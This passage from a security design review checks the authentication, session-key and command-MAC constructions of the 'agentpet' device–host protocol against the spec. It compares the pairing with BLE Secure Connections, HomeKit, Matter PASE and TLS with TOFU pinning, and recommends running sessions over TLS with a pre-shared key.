| Auth challenge `Nc` | 32 bytes CSPRNG from the host, base64url | **Missing** (length and encoding) |
| Auth nonce `Nn` | 32 bytes CSPRNG from the device, never reused | **Missing** |
| Auth transcript `T` | `SHA-256("agentpet-auth-v1" ‖ Nc ‖ Nn ‖ len8(deviceId) ‖ deviceId ‖ hostId)` | **Missing** |
| Device auth MAC | `HMAC-SHA256(K, "dev" ‖ T)` | Partial (unbound string concat) |
| Host auth MAC | `HMAC-SHA256(K, "host" ‖ T)` | Partial (covers only the nonce) |
| Session key d→h | `HKDF(salt=T, IKM=K, info="agentpet-session-d2h", 32)` | Partial (`"agentpet-session"`, salt encoding unstated) |
| Session key h→d | `HKDF(salt=T, IKM=K, info="agentpet-session-h2d", 32)` | **Missing** (host→device unsigned) |
| Command MAC input | `"agentpet-cmd-v1" ‖ u64be(ctr) ‖ u32be(len) ‖ body bytes` | Partial (`ctr|type|canonical body`) |
| Counter | Per direction, starts at 1, u53, strictly increasing; a bad MAC does not advance it | Partial |
| MAC encoding | base64url of the full 32-byte HMAC-SHA256; no truncation; constant-time compare | Partial (base64 only for commands) |
| Asset hash | FNV-1a 64 → 16 lowercase hex. Integrity only against corruption, **not** an attacker | Present (purpose should be stated) |
| Pet id | `"p"` + 16 lowercase hex (FNV-1a 64) | Present; add a regex the device validates |
| Host key storage | Keychain, `ThisDeviceOnly`, not synchronizable | Partial |
| Device key storage | ESP32: flash encryption (Release) + Secure Boot v2 + NVS encryption | Partial |

---

## 6. Comparison with established designs

| Design | What it does | Fit here |
|---|---|---|
| **BLE LE Secure Connections, numeric comparison** | Ephemeral P-256 ECDH, a responder commitment `Cb = f4(PKb, PKa, Nb)`, then nonces, then `g2(PKa, PKb, Na, Nb) mod 10⁶`, confirmed on **both** devices, then DHKey checks (key confirmation). | The closest model. The spec copies its UX but leaves out the three parts that make it secure: commitment, both-side confirmation, key confirmation. The F1 pseudo-code is BLE SC adapted to X25519. Recommended. |
| **HomeKit (HAP) pairing** | SRP-6a with an 8-digit setup code, then long-term Ed25519 identities exchanged under the SRP session key. Pair-verify is a Station-to-Station ECDH signed by both long-term keys, giving channel binding and an encrypted session (ChaCha20-Poly1305). | Stronger: it is a PAKE, and every session is encrypted and bound. It needs SRP on both sides. CryptoKit has no SRP; mbedTLS doesn't ship it either. Heavier than necessary. |
| **Matter PASE** | SPAKE2+ with a passcode; the device shows or carries the passcode and the commissioner enters it. Each online attempt gives one guess. | Very good security per attempt, without the commitment subtleties. The user *types* the code on the Mac, which suits a device with a display. ESP-IDF has EC-JPAKE in mbedTLS (used by Thread), but Swift needs a third-party PAKE. A reasonable v2 option. |
| **WebSocket over TLS with TOFU pinning** | The device pins the host certificate key on first use. | TOFU alone fails F5/F1-style first contact on a hostile LAN, unless the first contact is verified by an SAS over the TLS exporter. Combined, it gives confidentiality, host→device integrity and channel binding in one step, and removes the need for §6.1. |

**Recommendation:**
- **v1:** fix pairing as in F1/F2/F5, and use the auth construction from F6. Signing commands only (F4, exact-bytes
  form) is acceptable for v1 *without approvals*.
- **v2 (or v1.x, before approvals):** run the session over **TLS 1.2/1.3 with the paired key K as an external
  PSK**, with `identity = deviceId` and `PSK = HKDF(K, "agentpet-tls-psk")`.
  - mbedTLS on ESP-IDF supports PSK cipher suites (and TLS 1.3 PSK in recent IDF).
  - Network.framework exposes `sec_protocol_options_add_pre_shared_key`.
  - **Uncertain:** I haven't verified which TLS versions and suites Network.framework's PSK path accepts. Check this
    before committing to it.

  This one change gives confidentiality, signed host→device data, channel binding, and replay protection. It
  removes §6.1, `K_s` and the canonicalisation problem entirely. Unpaired viewers stay on `ws://` with the reduced
  data set from F9.
